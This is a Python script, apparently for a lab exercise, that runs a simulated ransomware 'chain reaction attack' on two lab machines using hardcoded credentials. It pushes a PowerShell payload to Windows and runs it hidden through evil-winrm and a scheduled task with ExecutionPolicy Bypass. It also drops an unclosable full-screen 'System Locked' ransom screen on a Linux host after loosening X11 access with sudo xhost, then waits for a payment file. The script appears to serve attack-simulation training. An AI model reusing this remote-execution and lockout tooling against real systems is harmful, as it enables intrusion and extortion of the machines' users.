#!/usr/bin/env python3
import sys
import paramiko
import time
import subprocess

# --- LAB CREDENTIALS ---
TARGET_KALI = "172.16.1.100"
TARGET_WIN = "172.16.1.102"
USERNAME = "CEO"
PASSWORD = "CEOPass123!"

def deploy_windows():
    print("[*] Step 1: Deploying and Triggering Windows VM...")
    
    print("[*] Uploading test_payload.ps1 to Windows...")
    scp_cmd = [
        "scp", "-o", "StrictHostKeyChecking=no",
        "test_payload.ps1",
        f"{USERNAME}@{TARGET_WIN}:C:/Windows/Temp/"
    ]
    try:
        subprocess.run(scp_cmd, check=True)
    except subprocess.CalledProcessError:
        print("[-] SCP to Windows failed. Check credentials/connectivity.")
        sys.exit(1)

    # Clean up any old PAID.txt file before starting to prevent instant triggers
    print("[*] Clearing old PAID.txt file if it exists...")
    try:
        clean_ssh = paramiko.SSHClient()
        clean_ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        clean_ssh.connect(TARGET_WIN, username=USERNAME, password=PASSWORD, timeout=10)
        clean_ssh.exec_command('del C:\\Windows\\Temp\\PAID.txt')
        clean_ssh.close()
    except Exception:
        pass

    print("[*] Triggering Windows GUI via Scheduled Task...")
    ps_command = (
        "$Action = New-ScheduledTaskAction -Execute 'powershell.exe' "
        "-Argument '-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\\Windows\\Temp\\test_payload.ps1'; "
        f"$Principal = New-ScheduledTaskPrincipal -UserId '{USERNAME}' -LogonType Interactive; "
        "$Settings = New-ScheduledTaskSettingsSet -ExecutionTimeLimit 0; "
        "Register-ScheduledTask -TaskName 'LabSim' -Action $Action -Principal $Principal -Settings $Settings -Force; "
        "Start-ScheduledTask -TaskName 'LabSim'"
    )
    
    evil_winrm_cmd = ["evil-winrm", "-i", TARGET_WIN, "-u", USERNAME, "-p", PASSWORD]
    try:
        process = subprocess.Popen(evil_winrm_cmd, stdin=subprocess.PIPE, text=True)
        process.communicate(input=f"{ps_command}\nexit\n", timeout=15)
        print("[+] Windows attack launched.")
    except Exception as e:
        print(f"[-] Failed to trigger Windows task: {e}")
        sys.exit(1)

def attack_kali():
    print("[*] Step 2: Attacking Kali VM...")
    
    payload_script = """#!/usr/bin/env python3
import tkinter as tk
import time
import subprocess
import threading

def force_fullscreen():
    time.sleep(0.5)
    try:
        subprocess.run(["xdotool", "search", "--name", "System Locked", "windowmove", "0", "0"], check=False)
        subprocess.run(["xdotool", "search", "--name", "System Locked", "windowsize", "100%", "100%"], check=False)
        subprocess.run(["xdotool", "search", "--name", "System Locked", "windowraise"], check=False)
    except Exception:
        pass

root = tk.Tk()
root.title("System Locked")
root.configure(background='black')
root.overrideredirect(True)
screen_width = root.winfo_screenwidth()
screen_height = root.winfo_screenheight()
root.geometry(f"{screen_width}x{screen_height}+0+0")
root.attributes('-topmost', True) 

lbl = tk.Label(root, text="Your Kali files have been simulated-encrypted!\\n\\nPay the ransom on the Windows Device to unlock BOTH machines.", 
               fg="lime", bg="black", font=("Courier", 26, "bold"))
lbl.pack(expand=True, fill='both')

root.protocol("WM_DELETE_WINDOW", lambda: None)
threading.Thread(target=force_fullscreen, daemon=True).start()
root.mainloop()
"""

    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(TARGET_KALI, username=USERNAME, password=PASSWORD, timeout=10)
        
        sftp = ssh.open_sftp()
        with sftp.file('/tmp/test_ransom.py', 'w') as f:
            f.write(payload_script)
        ssh.exec_command("chmod +x /tmp/test_ransom.py")
        sftp.close()

        print("[*] Bypassing X11 authorization via xhost...")
        # Use sudo xhost to grant CEO permission to draw on the active screen
        ssh.exec_command(f"echo '{PASSWORD}' | sudo -S xhost +local:{USERNAME}")
        time.sleep(1) # Give it a second to apply

        exec_cmd = (
            f"export DISPLAY=:0; "
            f"unset XAUTHORITY; "
            f"nohup python3 /tmp/test_ransom.py > /tmp/gui_out.log 2>&1 &"
        )
        
        ssh.exec_command(exec_cmd)
        print("[+] Kali attack launched.")
        
        ssh.get_transport().set_keepalive(5)
        return ssh
    except Exception as e:
        print(f"[-] Failed to launch Kali attack: {e}")
        sys.exit(1)

def monitor_windows(ssh_kali):
    print("[*] Step 3: Monitoring Windows for payment...")
    print("    (Pay the ransom on the Windows VM to release both machines)")
    print("    Waiting for PAID.txt: ", end="", flush=True)
    
    try:
        win_ssh = paramiko.SSHClient()
        win_ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        win_ssh.connect(TARGET_WIN, username=USERNAME, password=PASSWORD, timeout=10)
        win_sftp = win_ssh.open_sftp()
    except Exception as e:
        print(f"\n[-] Monitor could not connect to Windows: {e}")
        return

    try:
        while True:
            time.sleep(2)
            try:
                win_sftp.stat('C:\\Windows\\Temp\\PAID.txt')
                print("\n\n[+] Payment detected on Windows VM! Ending Kali simulation...")
                
                kill_ssh = paramiko.SSHClient()
                kill_ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                kill_ssh.connect(TARGET_KALI, username=USERNAME, password=PASSWORD, timeout=10)
                
                # Use brackets to prevent killing the SSH session itself
                kill_ssh.exec_command("pkill -f '[t]est_ransom.py'")
                kill_ssh.close()
                
                win_sftp.remove('C:\\Windows\\Temp\\PAID.txt')
                break
            except IOError:
                print(".", end="", flush=True)
                pass
            except Exception as e:
                print(f"\n[-] Error checking file: {e}")
                break
    except KeyboardInterrupt:
        print("\n\n[*] Ctrl+C detected. Aborting monitor and cleaning up...")
        ssh_kali.exec_command("pkill -f '[t]est_ransom.py'")
        print("[*] Kali GUI killed.")
    finally:
        win_sftp.close()
        win_ssh.close()
        ssh_kali.close()
        print("[+] Monitoring ended.")

if __name__ == "__main__":
    print("=== STARTING CHAIN REACTION ATTACK ===")
    deploy_windows()
    kali_ssh_conn = attack_kali()
    monitor_windows(kali_ssh_conn)
